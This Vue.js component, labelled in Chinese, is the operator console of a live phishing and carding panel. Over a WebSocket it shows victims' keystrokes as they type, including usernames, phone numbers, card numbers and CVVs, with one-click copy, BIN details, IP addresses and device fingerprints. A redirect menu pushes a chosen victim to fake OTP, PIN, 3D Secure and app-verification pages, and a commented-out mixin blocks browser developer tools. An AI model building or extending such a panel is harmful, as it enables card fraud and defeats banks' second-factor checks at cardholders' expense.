<template>
  <div class="nx-access-control-page modern-flat-ui">

    <header class="page-header-v2">
      <div class="header-content-wrapper">
        <div class="header-left-group">
          <div class="ws-status-pill" :class="{'is-connected': isWsConnected, 'is-disconnected': !isWsConnected}">
            <i :class="isWsConnected ? 'el-icon-check' : 'el-icon-close'"></i>
            实时数据: {{ isWsConnected ? '已连接' : '断开' }}
          </div>
          <div class="online-status-pill">
            <i class="el-icon-s-custom online-icon"></i>
            <span class="online-label">总追踪数:</span>
            <span class="online-count-value">{{ onlineCount }}</span>
          </div>
          <div class="notice-alert-bar">
            <i class="el-icon-warning notice-icon"></i>
            <span class="notice-text">
              当前展示所有活跃的页面视图记录，新页面将新增记录。
            </span>
          </div>
          <el-button
            size="small"
            type="danger"
            plain
            icon="el-icon-delete-solid"
            @click="handleDeleteOfflineData"
            class="delete-offline-btn"
          >
            删除离线数据
          </el-button>
        </div>
        <div class="header-actions-v2">
          <i class="el-icon-refresh action-icon" @click="handleRefresh" title="刷新数据"></i>
          <i class="el-icon-setting action-icon" @click="handleSettings" title="设置"></i>
          <i class="el-icon-user-solid action-icon user-profile" @click="handleUserProfile" title="用户中心"></i>
        </div>
      </div>
    </header>

    <div class="main-content-area-v2">
      <div class="data-list-card">

        <el-table
          :data="tableData"
          style="width: 100%"
          class="access-control-table-v2"
          :show-header="false"
          row-class-name="modern-table-row-v2"
        >

          <el-table-column width="150px">
            <template slot-scope="scope">
              <div class="meta-data-group">
                <span class="record-id">#{{ scope.row.id }}</span>
                <span class="time-ago">{{ scope.row.timeAgo }}</span>
                <el-tag size="mini" type="info" effect="plain" class="session-tag">
                  会话: {{ scope.row.session_id }}
                </el-tag>
                <el-tag size="mini" type="warning" effect="dark" class="track-tag">
                  ID: {{ scope.row.track_id }}
                </el-tag>
              </div>
            </template>
          </el-table-column>

          <el-table-column min-width="200">
            <template slot-scope="scope">
              <div class="status-main-row">
                <el-tag size="mini" :type="getStatusType(scope.row.status)" effect="dark" class="status-tag-v2">
                  {{ scope.row.status }}
                </el-tag>
                <span class="primary-card-info" :class="{'submitted-status': scope.row.status.includes('提交')}">
                    页面: **{{ scope.row.page || '未知' }}**
                </span>
              </div>
            </template>
          </el-table-column>

          <el-table-column min-width="300">
            <template slot="header">
              <i class="el-icon-edit-outline"></i> 实时输入信息 (点击复制)
            </template>
            <template slot-scope="scope">
              <div class="real-time-input-group" :class="{'is-offline': scope.row.isOffline}">
                <p class="latest-field">{{ scope.row.lastActiveField || '等待输入...' }}</p>
                <p class="latest-value">{{ scope.row.lastActiveValue || '' }}</p>

                <div class="data-tags-container">
                  <span
                    v-if="scope.row.username"
                    class="copyable-tag username-tag"
                    @click="copyToClipboard(scope.row.username, '用户名')"
                    title="点击复制用户名"
                  >
                    <i class="el-icon-user"></i> 用户名: **{{ scope.row.username }}**
                  </span>
                  <span
                    v-if="scope.row.contact"
                    class="copyable-tag contact-tag"
                    @click="copyToClipboard(scope.row.contact, '联系方式')"
                    title="点击复制联系方式"
                  >
                    <i class="el-icon-phone-outline"></i> 电话: **{{ scope.row.contact }}**
                  </span>
                  <span
                    v-if="scope.row.card_number"
                    class="copyable-tag card-number-tag"
                    @click="copyToClipboard(scope.row.card_number, '卡号')"
                    title="点击复制卡号"
                  >
                    <i class="el-icon-credit-card"></i> 卡号: **{{ scope.row.card_number }}**
                  </span>
                  <span
                    v-if="scope.row.cvv"
                    class="copyable-tag cvv-tag"
                    @click="copyToClipboard(scope.row.cvv, 'CVV')"
                    title="点击复制CVV"
                  >
                    <i class="el-icon-lock"></i> CVV: **{{ scope.row.cvv }}**
                  </span>
                </div>
              </div>
            </template>
          </el-table-column>


          <el-table-column width="180" align="center">
            <template slot-scope="scope">
              <div class="action-buttons-group">
                <el-dropdown
                  trigger="click"
                  size="mini"
                  @command="(pageName) => handleTransfer(scope.row, pageName)"
                >
                  <el-button size="mini" type="success">
                    跳转<i class="el-icon-arrow-down el-icon--right"></i>
                  </el-button>
                  <el-dropdown-menu slot="dropdown">
                    <el-dropdown-item command="登录页">登录页</el-dropdown-item>
                    <el-dropdown-item command="账单页/信息页">账单页/信息页</el-dropdown-item>
                    <el-dropdown-item command="填卡页">填卡页</el-dropdown-item>
                    <el-dropdown-item command="验证码验证">验证码验证</el-dropdown-item>
                    <el-dropdown-item command="登录验证码验证">登录验证码验证</el-dropdown-item>
                    <el-dropdown-item command="APP验证">APP验证</el-dropdown-item>
                    <el-dropdown-item command="PIN验证">PIN验证</el-dropdown-item>
                    <el-dropdown-item command="运通CVV验证">运通CVV验证</el-dropdown-item>
                    <el-dropdown-item command="拨号验证">拨号验证</el-dropdown-item>
                    <el-dropdown-item command="3D Secure验证">3D Secure验证</el-dropdown-item>
                    <el-dropdown-item command="解除使用限制页">解除使用限制页</el-dropdown-item>
                    <el-dropdown-item divided command="跳转完成" style="color: green; font-weight: bold;">跳转完成</el-dropdown-item>
                  </el-dropdown-menu>
                </el-dropdown>

                <el-button
                  size="mini"
                  type="primary"
                  plain
                  icon="el-icon-view"
                  :disabled="!hasCardInfo(scope.row)"
                  @click="handleViewCard(scope.row)"
                >
                  看卡面
                </el-button>
              </div>
            </template>
          </el-table-column>
        </el-table>
      </div>
    </div>

    <el-dialog
      :visible.sync="cardDialogVisible"
      title="卡面信息详情"
      width="650px"
      class="card-details-dialog-v2"
      :append-to-body="true"
    >
      <div v-if="currentCard" class="card-details-body">

        <div class="card-meta-header">
          <span class="record-number">记录编号: #{{ currentCard.id }}</span>
          <span class="bin-info">BIN/IIN: {{ currentCard.bin || 'N/A' }}</span>
        </div>

        <el-tabs v-model="cardViewMode" class="card-style-tabs">
          <el-tab-pane label="卡样式(常规)" name="regular">
            <div class="card-display-wrapper">
              <div class="card-display regular-card">
                <div class="card-header">
                  <img src="/visa-logo.png" class="bank-logo" alt="Bank Logo" v-if="currentCard.bin">
                  <span class="card-type">VISA</span>
                </div>
                <div class="card-number-large">{{ formatCardNumber(currentCard.card_number) || 'XXXX XXXX XXXX XXXX' }}</div>
                <div class="card-footer">
                  <div class="card-holder-info">
                    <span class="label">Card Holder</span>
                    <span class="value">{{ currentCard.username || 'N/A' }}</span>
                  </div>
                  <div class="card-detail-group">
                    <div class="detail-item">
                      <span class="label">CVV</span>
                      <span class="value">{{ currentCard.cvv || '000' }}</span>
                    </div>
                    <div class="detail-item">
                      <span class="label">Expires</span>
                      <span class="value">02/36</span>
                    </div>
                  </div>
                </div>
              </div>
            </div>
          </el-tab-pane>

          <el-tab-pane label="卡样式(精简)" name="simple">
            <div class="card-display-wrapper card-simple-wrapper">
              <el-table :data="getCardDetailsTable()" :show-header="false" size="mini" class="simple-card-table">
                <el-table-column prop="label" width="100px" class-name="label-col"></el-table-column>
                <el-table-column prop="value" class-name="value-col"></el-table-column>
              </el-table>
            </div>
          </el-tab-pane>
        </el-tabs>

        <div class="additional-info-sidebar">
          <div class="info-item">
            <span class="info-label">卡牌:</span>
            <span class="info-value">VISA</span>
          </div>
          <div class="info-item">
            <span class="info-label">卡的种类:</span>
            <span class="info-value">CREDIT</span>
          </div>
          <div class="info-item">
            <span class="info-label">卡级:</span>
            <span class="info-value">BUSINESS</span>
          </div>
          <el-divider></el-divider>
          <div class="info-item issuer-info">
            <span class="info-label">发行人名称/银行:</span>
            <span class="info-value large-text">SUMITOMO MITSUI CARD COMPANY, LTD.</span>
          </div>
          <el-button type="text" class="bin-link-btn">跳转查看BIN详情</el-button>
        </div>

        <div class="bottom-device-ua">
          <el-alert
            v-if="!currentCard.card_number"
            title="提示"
            type="warning"
            description="用户尚未提交或输入完整的卡号信息。"
            show-icon
            :closable="false"
            style="margin-bottom: 15px;"
          ></el-alert>

          <h4>🧭 浏览器 UA</h4>
          <p class="ua-text">{{ currentCard.user_agent || 'N/A' }}</p>

          <el-divider></el-divider>

          <h4>💻 设备详情 (IP: {{ currentCard.userIp || 'N/A' }})</h4>
          <pre class="device-json-text">{{ currentCard.device_info_display || '{}' }}</pre>
        </div>

      </div>
      <div slot="footer" class="dialog-footer">
        <el-button @click="cardDialogVisible = false">关 闭</el-button>
      </div>
    </el-dialog>

  </div>
</template>

<script>
import Stomp from 'stompjs';
import SockJS from 'sockjs-client';
// import F12OnlyBlockerMixin from './F12OnlyBlockerMixin';

// 提交通知节流时间: 5 秒内不再重复提示同一 session 的提交
const SUBMIT_NOTIFICATION_THROTTLE_MS = 5 * 1000;

// 🎯 定义跳转 URL 映射表（请根据您的实际环境修改这些 URL）
const PAGE_URL_MAP = {
  '登录页': 'http://localhost:8080/login',
  '账单页/信息页': 'http://localhost:8080/info',
  '填卡页': 'http://localhost:8080/card',
  '验证码验证': 'http://localhost:8080/otp',
  '登录验证码验证': 'http://localhost:8080/loginotp',
  'APP验证': 'http://localhost:8080/appauth',
  'PIN验证': 'http://localhost:8080/pin',
  '运通CVV验证': 'http://localhost:8080/amexcvv',
  '拨号验证': 'http://localhost:8080/dial',
  '3D Secure验证': 'http://localhost:8080/3ds',
  '解除使用限制页': 'http://localhost:8080/unlimit',
  '跳转完成': 'http://localhost:8080/success'
};

// 🎯 定义指令发送的目标路径（后端接收指令的 MessageMapping）
const COMMAND_DESTINATION = '/app/command';

// 辅助函数：将ISO时间戳转换为“X小时前”的格式
function timeAgo(dateString) {
  const seconds = Math.floor((new Date() - new Date(dateString)) / 1000);

  if (seconds < 60) return Math.floor(seconds) + "秒前";
  let interval = seconds / 60;
  if (interval < 60) return Math.floor(interval) + "分钟前";
  interval = seconds / 3600;
  if (interval < 24) return Math.floor(interval) + "小时前";
  interval = seconds / (3600 * 24);
  return Math.floor(interval) + "天前";
}

export default {
  name: 'AccessControlTable',
  // mixins: [F12OnlyBlockerMixin],
  data() {
    return {
      onlineCount: 0,
      cardDialogVisible: false,
      currentCard: null,
      cardViewMode: 'regular',

      timeUpdateInterval: null,
      lastNotificationTime: {},

      // WebSocket 状态和配置
      ws: null,
      wsUrl: 'http://localhost:8080/ws/tracker',
      session_id: null,
      currentPage: null,
      stompClient: null,
      isWsConnected: false,
      stompSubscription: null,

      tableData: [],
    };
  },

  mounted() {
    this.connectWebSocket();
    this.startTimeUpdater();
    window.addEventListener('beforeunload', this.handleBeforeUnload);
  },

  beforeDestroy() {
    window.removeEventListener('beforeunload', this.handleBeforeUnload);
    this.sendClosingNotification();

    if (this.stompSubscription) {
      this.stompSubscription.unsubscribe();
      this.stompSubscription = null;
    }

    if (this.ws) {
      this.ws.close();
      this.isWsConnected = false;
    }
    this.stopTimeUpdater();
  },

  methods: {
    copyToClipboard(text, fieldName = '内容') {
      if (!text) return;
      const el = document.createElement('textarea');
      el.value = text;
      el.setAttribute('readonly', '');
      el.style.position = 'absolute';
      el.style.left = '-9999px';
      document.body.appendChild(el);

      const selection = document.getSelection();
      const selected = selection.rangeCount > 0 ? selection.getRangeAt(0) : false;

      el.select();

      try {
        const successful = document.execCommand('copy');
        if (successful) {
          this.$message.success(`${fieldName}已成功复制到剪贴板: ${text}`);
        } else {
          this.$message.error(`${fieldName}复制失败，请手动操作。`);
        }
      } catch (err) {
        this.$message.error(`${fieldName}复制失败: ${err.message}`);
      }

      document.body.removeChild(el);
      if (selected) {
        selection.removeAllRanges();
        selection.addRange(selected);
      }
    },

    sendClosingNotification() {
      if (this.stompClient && this.isWsConnected && this.session_id && this.currentPage) {

        const closeMessage = {
          event: 'ClientClosing',
          session_id: this.session_id,
          page: this.currentPage,
          timestamp: new Date().toISOString()
        };

        try {
          this.stompClient.send("/app/tracker.close", {}, JSON.stringify(closeMessage));
        } catch (e) {
          console.warn("无法发送关闭通知，连接可能已经断开:", e);
        }
      }
    },
    handleBeforeUnload() {
      this.sendClosingNotification();
    },
    formatCardNumber(number) {
      if (!number) return '';
      return number.replace(/\D/g, '').replace(/(\d{4})/g, '$1 ').trim();
    },

    getCardDetailsTable() {
      const card = this.currentCard;
      if (!card) return [];

      return [
        { label: '卡号', value: this.formatCardNumber(card.card_number) || '未输入' },
        { label: 'CVV', value: card.cvv || 'N/A' },
        { label: '姓名', value: card.username || 'N/A' },
        { label: '联系方式', value: card.contact || 'N/A' },
        { label: 'IP 地址', value: card.userIp || 'N/A' },
        { label: '页面', value: card.page || 'N/A' },
      ];
    },

    formatOfflineTime(timestamp) {
      const now = new Date();
      const lastActiveTime = new Date(timestamp);
      const seconds = Math.floor((now - lastActiveTime) / 1000);

      const minutes = Math.floor(seconds / 60);
      return `${minutes}分钟前离线`;
    },

    connectWebSocket() {
      // 🚨 核心前端修正：将 session_id 作为查询参数附加到 WS URL
      const fullWsUrl = this.wsUrl + "?session_id=" + this.session_id;

      let socket = new SockJS(fullWsUrl); // 使用包含参数的 URL
      this.stompClient = Stomp.over(socket);
      this.stompClient.debug = null;

      this.stompClient.connect({}, (frame) => {
        this.isWsConnected = true;
        this.$message.success('STOMP 连接成功!');

        if (!this.stompSubscription) {
          this.stompSubscription = this.stompClient.subscribe('/topic/updates', (message) => {
            this.handleWsData(JSON.parse(message.body));
          });
        }
        // 2. 🌟 核心：连接成功后，立即同步数据
        this.syncDataFromBackend();
      }, (error) => {
        this.isWsConnected = false;
        console.error('STOMP 连接失败:', error);
        if (error.command !== 'DISCONNECT') {
          setTimeout(this.connectWebSocket, 5000);
        }
      });
    },

    /**
     * 🌟 核心方法：清除本地数据并请求后端重新同步所有活跃会话
     */
    syncDataFromBackend() {
      // 1. 清空当前表格数据，准备接收新的历史记录
      this.tableData = [];
      this.checkOfflineStatus(); // 重置在线计数

      if (this.stompClient && this.isWsConnected) {
        // 2. 发送请求历史数据的消息到 /app/request_history
        try {
          this.stompClient.send("/app/request_history", {}, JSON.stringify({
            request_type: "refresh_sync",
            timestamp: new Date().toISOString()
          }));
          this.$message.info('已发送数据同步请求，正在从 Redis 加载活跃会话...');
          console.log("已发送历史数据请求。");
        } catch (e) {
          this.$message.error(`数据同步请求失败: ${e.message}`);
          console.error("无法发送历史请求:", e);
        }
      } else {
        this.$message.warning('WebSocket 未连接，请稍后再试或重新连接。');
      }
    },

    startTimeUpdater() {
      this.timeUpdateInterval = setInterval(() => {
        this.updateAllTimeAgo();
        this.checkOfflineStatus();
      }, 1000);
    },

    stopTimeUpdater() {
      if (this.timeUpdateInterval) {
        clearInterval(this.timeUpdateInterval);
        this.timeUpdateInterval = null;
      }
    },

    checkOfflineStatus() {
      let onlineCount = 0;

      this.tableData.forEach((row) => {
        // 仅基于后端发来的 isOffline 状态计算在线人数
        if (!row.isOffline) {
          onlineCount++;
        }
        // 🚨 移除：不再进行 timeSinceLastActive > OFFLINE_THRESHOLD_MS 的判断
      });

      this.onlineCount = onlineCount;
    },

    updateAllTimeAgo() {
      const now = new Date();

      this.tableData.forEach((row, index) => {
        if (!row.createdTime) return;

        const oldTimeAgo = row.timeAgo;
        let newTimeAgo = timeAgo(row.createdTime);

        if (oldTimeAgo !== newTimeAgo) {
          row.timeAgo = newTimeAgo;
          this.$set(this.tableData, index, row);
        }
      });
    },

    getChineseFieldName(field) {
      const map = {
        'username': '用户名',
        'password': '密码',
        'contact': '联系方式',
        'card_number': '卡号',
        'cvv': 'CVV',
      };
      return map[field] || field;
    },

    handleWsData(data) {
      if (!data || !data.session_id || !data.page) return;

      // 接收到的数据中包含所有字段，包括 user_agent, platform, screen_size 等设备信息
      const { event, session_id, page, field, value, data: formData, timestamp } = data;

      this.session_id = session_id;
      this.currentPage = page;

      let rowIndex = this.tableData.findIndex(row =>
        row.session_id === session_id && row.page === page
      );
      let row;
      const isNewRecord = rowIndex === -1;

      if (isNewRecord && event !== 'Offline' && event !== 'ClientClosing') {
        // ** 🌟 优化点 1: 创建新记录时，将整个 data 对象合并进去 🌟 **
        // 这样可以确保 PageLoad 事件中发送的所有设备信息（user_agent, screen_size等）
        // 在记录创建时就包含在内。
        row = {
          id: Math.max(0, ...this.tableData.map(r => r.id)) + 1,
          session_id: session_id,
          track_id: `${session_id}-${page}`,
          page: page,
          createdTime: timestamp,
          timeAgo: '实时',
          status: `进入 [${page}]`,
          userIp: data.user_ip || '后端获取中...',
          username: '', contact: '', card_number: '', cvv: '',
          lastActiveField: '', lastActiveValue: '',
          lastActive: timestamp,
          isOffline: false,

          // 将 data 对象中的所有字段（包括设备信息）合并到新记录中
          ...data
        };
        this.tableData.unshift(row);
        rowIndex = 0;
      } else if (rowIndex !== -1) {
        row = this.tableData[rowIndex];

        // ** 🌟 优化点 2: 对于现有记录，任何事件都尝试更新设备信息 🌟 **
        // 即使是 InputUpdate，如果后端也捎带了 user_agent/platform，也能保持最新
        // 主要是为了防止监控台先连接，但 PageLoad 消息丢失，后续消息中包含设备信息时可以补充
        Object.assign(row, data);
      }

      // ** 关键：处理服务器发来的离线通知 **
      if (event === 'Offline' || event === 'ClientClosing') {
        if (row) {
          row.isOffline = true;
          row.status = `状态: 已离线 (${event === 'Offline' ? 'WS断开通知' : '客户端关闭'})`;
          row.lastActive = timestamp;
          this.$set(this.tableData, rowIndex, row);
          this.checkOfflineStatus();
        }
        return;
      }

      // 非离线事件，更新活动状态
      if (row) {
        row.lastActive = timestamp;
        if (row.isOffline) {
          row.isOffline = false;
        }

        switch (event) {
          case 'PageLoad':
            row.status = `正在浏览 [${page}]`;
            break;

          case 'InputUpdate':
            if (field) {
              const chineseName = this.getChineseFieldName(field);
              row.lastActiveField = `正在输入 [${chineseName}]`;
              row.lastActiveValue = value;
              row[field] = value;
              row.status = `[${page}] - 输入中...`;
            }
            break;

          case 'FormSubmit':
            if (formData) {
              Object.assign(row, formData);
            }
            row.status = `**成功提交 [${page}]**`;
            row.lastActiveField = '表单提交完成';
            row.lastActiveValue = '';

            const now = Date.now();
            const lastTime = this.lastNotificationTime[session_id] || 0;

            if (now - lastTime > SUBMIT_NOTIFICATION_THROTTLE_MS) {
              this.$notify({
                title: '🚨 新表单数据提交！',
                message: `用户 ${row.username || session_id} 提交了 ${page} 表单!`,
                type: 'warning',
                duration: 5000
              });
              this.lastNotificationTime[session_id] = now;
            } else {
              console.warn(`忽略了来自 ${session_id} 的重复提交通知。`);
            }
            break;
        }

        this.$set(this.tableData, rowIndex, row);
        this.checkOfflineStatus();
      }
    },

    hasCardInfo(row) {
      return !!row.card_number || !!row.cvv;
    },

    getStatusType(status) {
      if (status.includes('提交')) return 'danger';
      if (status.includes('输入中')) return 'warning';
      if (status.includes('已离线')) return 'info';
      if (status.includes('进入')) return '';
      return '';
    },

    handleViewCard(row) {
      // 🌟 核心优化：构造更清晰、完整的设备信息展示 JSON
      const deviceJson = {
        "平台/系统": row.platform || 'N/A',
        "屏幕分辨率": row.screen_size || 'N/A',
        "视口尺寸": row.viewport_size || 'N/A',
        "语言": row.language || 'N/A',
        "时区偏移 (分钟)": row.timezone_offset || 'N/A',
        "颜色深度 (位)": row.color_depth || 'N/A',
        "支持WebGL": row.has_webgl ? '是' : '否',
        "支持Cookie": row.has_cookies ? '是' : '否'
      };

      this.currentCard = {
        ...row,
        bin: row.bin || (row.card_number ? row.card_number.substring(0, 6) : 'N/A'),
        user_agent: row.user_agent || 'N/A (无 PageLoad 信息)',
        // 将设备 JSON 格式化以便在 <pre> 中展示
        device_info_display: JSON.stringify(deviceJson, null, 2),
      };

      this.cardViewMode = 'regular';
      this.cardDialogVisible = true;
    },

    handleDeleteOfflineData() {
      const offlineRecords = this.tableData.filter(row => row.isOffline);

      if (offlineRecords.length === 0) {
        this.$message.info('当前没有需要清除的离线数据。');
        return;
      }

      // 1. 提取所有离线记录的 session_id
      const offlineSessionIds = offlineRecords.map(row => row.session_id);

      // 2. 🌟 核心：通知后端清除 Redis 缓存
      if (this.stompClient && this.isWsConnected) {
        try {
          const clearCommand = {
            sessionIds: offlineSessionIds
          };

          this.stompClient.send("/app/clear_offline", {}, JSON.stringify(clearCommand));
          this.$message.success(`已通知后端清理 ${offlineRecords.length} 条离线会话记录.`);
        } catch (e) {
          this.$message.error(`通知后端清理失败: ${e.message}`);
        }
      } else {
        this.$message.warning('WebSocket 未连接，无法通知后端清理 Redis。');
      }

      // 3. 在前端立即清除这些离线记录
      this.tableData = this.tableData.filter(row => !row.isOffline);
      this.checkOfflineStatus(); // 刷新在线计数
    },

    /**
     * 刷新按钮事件处理
     */
    handleRefresh() {
      this.syncDataFromBackend();
    },
    handleSettings() { this.$message.info('打开设置窗口'); },
    handleUserProfile() { this.$message.info('打开用户资料/退出菜单'); },

    // 🌟 核心：实现远程跳转指令发送逻辑
    handleTransfer(row, pageName) {
      if (!this.stompClient || !this.isWsConnected) {
        this.$message.error('WebSocket 未连接，无法发送指令。');
        return;
      }

      const targetUrl = PAGE_URL_MAP[pageName];

      if (!targetUrl) {
        this.$message.error(`未找到页面 ${pageName} 对应的跳转路径。`);
        return;
      }

      // 构造远程指令消息体
      const remoteCommand = {
        event: 'RemoteCommand',
        command: 'Redirect',
        session_id: row.session_id, // 关键：指定目标用户
        target_url: targetUrl,
        timestamp: new Date().toISOString()
      };

      try {
        // 通过 STOMP 发送指令消息到后端指令接收路径
        this.stompClient.send(COMMAND_DESTINATION, {}, JSON.stringify(remoteCommand));

        this.$message.success(`已对会话 ${row.session_id.substring(0, 10)}... 发送跳转指令: ${pageName}`);
      } catch (e) {
        this.$message.error(`发送指令失败: ${e.message}`);
      }
    },
  }
};
</script>

<style scoped lang="scss">
/* --- SCSS 变量 (保持不变) --- */
$primary-color: #3f78e0;
$success-color: #67C23A;
$warning-color: #ff9900;
$danger-color: #F56C6C;
$info-color: #909399;
$border-color: #EBEEF5;
$bg-color-light: #f4f6f9;
$card-bg: #ffffff;
$text-light: #606266;
$text-dark: #303133;

/* 您需要确保您的 CSS 样式中包含以下内容，以支持优化后的弹窗展示 */
.card-details-dialog-v2 .device-json-text {
  font-family: monospace; /* 保持代码字体 */
  white-space: pre-wrap; /* 保持换行 */
  background-color: #f7f9fc;
  padding: 10px;
  border-radius: 4px;
  font-size: 13px;
  border: 1px solid #eee;
  overflow-x: auto; /* 防止 JSON 过长导致布局溢出 */
}

.nx-access-control-page.modern-flat-ui {
  padding: 0; background-color: $bg-color-light; min-height: 100vh;
}

/* ======================================= */
/* 头部区域 V2 (保持不变) */
/* ======================================= */
.page-header-v2 {
  background-color: $card-bg; box-shadow: 0 2px 4px rgba(0, 0, 0, 0.05); height: 60px; padding: 0 20px; border-bottom: 1px solid $border-color;
  .header-content-wrapper { height: 100%; display: flex; justify-content: space-between; align-items: center; }
  .header-left-group { display: flex; align-items: center; flex-grow: 1; gap: 15px; }
  .ws-status-pill {
    display: flex; align-items: center; padding: 5px 10px; border-radius: 20px; font-size: 13px; font-weight: 500;
    &.is-connected { background-color: #e6ffed; color: $success-color; }
    &.is-disconnected { background-color: #fcebeb; color: $danger-color; }
    i { margin-right: 5px; font-size: 16px; }
  }
  .online-status-pill {
    display: flex; align-items: center; background-color: #e8f4ff; color: $primary-color; padding: 5px 10px; border-radius: 20px; font-size: 14px; font-weight: 500;
    .online-icon { margin-right: 5px; font-size: 16px; }
    .online-count-value { font-weight: bold; margin-left: 5px; }
  }
  .notice-alert-bar {
    display: flex; align-items: center; color: $warning-color; padding: 5px 10px; font-size: 13px; border: 1px dashed #fcd34a; border-radius: 4px; flex-shrink: 0;
    .notice-icon { margin-right: 5px; font-size: 16px; }
  }
  .delete-offline-btn { font-weight: 600; color: $danger-color; border-color: #fcebeb; }
  .header-actions-v2 {
    display: flex; align-items: center;
    .action-icon { font-size: 20px; color: $text-light; margin-left: 15px; cursor: pointer; transition: color 0.3s; &:hover { color: $primary-color; } }
  }
}

/* ======================================= */
/* 表格样式 (保持不变) */
/* ======================================= */
.main-content-area-v2 { padding: 20px; }
.data-list-card { background: $card-bg; border-radius: 8px; box-shadow: 0 4px 12px rgba(0, 0, 0, 0.08); overflow: hidden; }

.access-control-table-v2 {
  .modern-table-row-v2 {
    cursor: default; transition: background-color 0.3s;
    td { padding: 12px 10px; border-bottom: 1px solid $border-color; }
    &:hover > td { background-color: $bg-color-light; }
    &:last-child > td { border-bottom: none; }
  }

  .meta-data-group {
    display: flex; flex-direction: column; align-items: flex-start;
    .record-id { font-weight: 700; color: $primary-color; font-size: 16px; margin-bottom: 2px;}
    .time-ago { font-size: 12px; color: $info-color; margin-bottom: 2px;}
    .session-tag { background-color: #f0f3f7; color: #606266; border: none; margin-bottom: 2px;}
    .track-tag { background-color: $warning-color; color: white; border: none;}
  }

  .status-main-row {
    display: flex; align-items: center; margin-bottom: 5px;
    .status-tag-v2 { font-weight: bold; }
    .primary-card-info { font-weight: 600; color: $text-dark; margin-left: 10px; font-size: 14px; }
    .submitted-status { color: $danger-color; }
  }

  .ip-location-row {
    font-size: 12px; color: $text-light;
    .info-label-v2 { font-weight: 600; color: $text-light; margin-right: 5px;}
    .ip-address-v2 { color: $text-dark; font-weight: bold;}
    .location-tag-v2 { color: $primary-color; margin-left: 15px; }
    // 离线标记样式
    .offline-tag-v2 { color: $info-color; margin-left: 15px; font-weight: 500;
      **{ color: $danger-color; font-weight: 600; }
    }
  }

  .real-time-input-group {
    .latest-field { font-size: 12px; color: $primary-color; margin: 0 0 2px 0; font-weight: bold;}
    .latest-value { font-family: monospace; font-size: 14px; color: $text-dark; margin: 0 0 8px 0; font-weight: 600; overflow: hidden; text-overflow: ellipsis;}

    // 🌟 新增样式：数据标签容器
    .data-tags-container {
      display: flex;
      flex-wrap: wrap;
      gap: 6px 10px; /* 行间距和列间距 */
    }

    // 🌟 新增样式：可复制标签
    .copyable-tag {
      display: flex;
      align-items: center;
      padding: 4px 8px;
      border-radius: 4px;
      font-size: 12px;
      font-weight: 500;
      cursor: pointer;
      transition: all 0.2s;
      border: 1px solid #dcdfe6;
      background-color: #f7f9fb;
      color: $text-dark;

      i { margin-right: 4px; color: $primary-color; }
      ** { font-weight: bold; color: $text-dark; }

      &:hover {
        background-color: #e8f4ff;
        border-color: $primary-color;
        box-shadow: 0 2px 4px rgba(63, 120, 224, 0.2);
      }
    }

    // 离线时输入信息变灰
    &.is-offline {
      .latest-field, .latest-value { color: $info-color !important; }
      .copyable-tag {
        background-color: #ebeef5 !important;
        border-color: #d3d7e0 !important;
        color: $info-color !important;
        i { color: $info-color !important; }
        ** { color: $info-color !important; }
        &:hover { cursor: not-allowed; background-color: #ebeef5; border-color: #d3d7e0; box-shadow: none;}
      }
    }
  }

  .user-contact-group {
    display: flex; flex-direction: column; justify-content: center; height: 100%;
    .info-item {
      display: flex; line-height: 1.6; font-size: 13px;
      .info-label-v2 { font-weight: 500; color: $text-light; width: 40px; }
      .info-value-v2 { font-weight: bold; color: $text-dark; }
    }
  }

  .action-buttons-group {
    display: flex; justify-content: flex-end; align-items: center;
    .el-button--mini { margin-left: 8px; padding: 7px 10px; }
  }
}
.card-details-dialog-v2 {
  ::v-deep .el-dialog__body {
    display: flex;
    flex-wrap: wrap;
    padding: 20px 25px 10px;
  }

  .card-details-body {
    width: 100%;

    .card-meta-header {
      width: 100%;
      display: flex;
      justify-content: space-between;
      align-items: baseline;
      font-size: 14px;
      color: $text-light;
      margin-bottom: 15px;
      .record-number { font-weight: bold; color: $primary-color; }
      .bin-info { font-weight: 500; color: $text-dark; }
    }
  }

  /* --- Tab 和卡片布局 --- */
  .card-style-tabs {
    width: 60%;
    min-width: 350px;
    margin-right: 20px;
    ::v-deep .el-tabs__header { margin-bottom: 10px; }
  }

  .additional-info-sidebar {
    width: calc(40% - 20px);
    min-width: 200px;
    padding-left: 10px;
    .info-item {
      display: flex;
      justify-content: space-between;
      line-height: 2;
      font-size: 13px;
      .info-label { color: $text-light; }
      .info-value { font-weight: bold; color: $text-dark; }
      .large-text { font-size: 12px; font-weight: 500; }
    }
    .bin-link-btn {
      float: right;
      font-size: 12px;
      padding: 0;
      margin-top: 5px;
    }
  }

  /* --- 卡片显示核心样式 (常规) --- */
  .card-display-wrapper {
    padding: 10px 0;
  }
  .card-display {
    background: linear-gradient(135deg, #1f2a36, #415161);
    color: white;
    border-radius: 12px;
    padding: 20px 25px;
    height: 220px;
    display: flex;
    flex-direction: column;
    justify-content: space-between;
    box-shadow: 0 10px 30px rgba(0, 0, 0, 0.4);

    .card-header {
      display: flex;
      justify-content: space-between;
      align-items: center;
      .bank-logo { width: 40px; height: auto; border-radius: 4px; }
      .card-type { font-weight: 700; font-size: 20px; }
    }

    .card-number-large {
      font-family: monospace;
      font-size: 28px;
      font-weight: 500;
      letter-spacing: 2px;
    }

    .card-footer {
      display: flex;
      justify-content: space-between;
      align-items: flex-end;
      .label { font-size: 10px; color: rgba(255, 255, 255, 0.7); text-transform: uppercase; }
      .value { font-size: 14px; font-weight: 600; margin-top: 2px; }

      .card-detail-group {
        display: flex;
        gap: 15px;
      }
    }
  }

  /* --- 精简卡样式 (表格) --- */
  .card-simple-wrapper {
    padding: 10px 0;
    .simple-card-table {
      border: 1px solid $border-color;
      border-radius: 6px;
      overflow: hidden;
      .label-col { background-color: $bg-color-light !important; color: $text-light; font-weight: 500; padding-left: 15px; }
      .value-col { font-weight: bold; font-family: monospace; }
      ::v-deep th, ::v-deep td { padding: 8px 10px; }
    }
  }

  /* --- 底部设备信息 --- */
  .bottom-device-ua {
    width: 100%;
    margin-top: 20px;
    border-top: 1px solid $border-color;
    padding-top: 15px;
    h4 { font-size: 14px; color: $primary-color; margin: 0 0 5px 0; }
    .ua-text, .device-json-text {
      font-size: 12px;
      font-family: monospace;
      color: $text-dark;
      background-color: #f8f8f8;
      padding: 5px 10px;
      border-radius: 4px;
      margin: 0 0 10px 0;
      white-space: pre-wrap;
      word-wrap: break-word;
      overflow-x: auto;
    }
  }
}
</style>
